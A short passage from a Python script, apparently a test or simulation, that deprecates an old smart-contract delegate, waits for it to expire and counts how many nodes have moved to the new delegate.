    order(ot[0]); step('the old code starts to expire',f.tx(ME,X[2],xx(old,0,E('deprecate()')))); D=int(f.sc(old,'getExpirationTime()'),16)-int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16); print('   it expires in',D/86400,'days'); wait(D+1)
    for a in ot[:3]: order(a)
    print('   on the new code',sum('0x'+f.sc(a,'getEffectiveDelegate()')[-40:]==X[1] for a in G),'of',len(G))
try: rocket()
except Exception as e: print('FAILED',repr(e)[:300],traceback.format_exc()[-600:])
finally: print('END'); f.close()
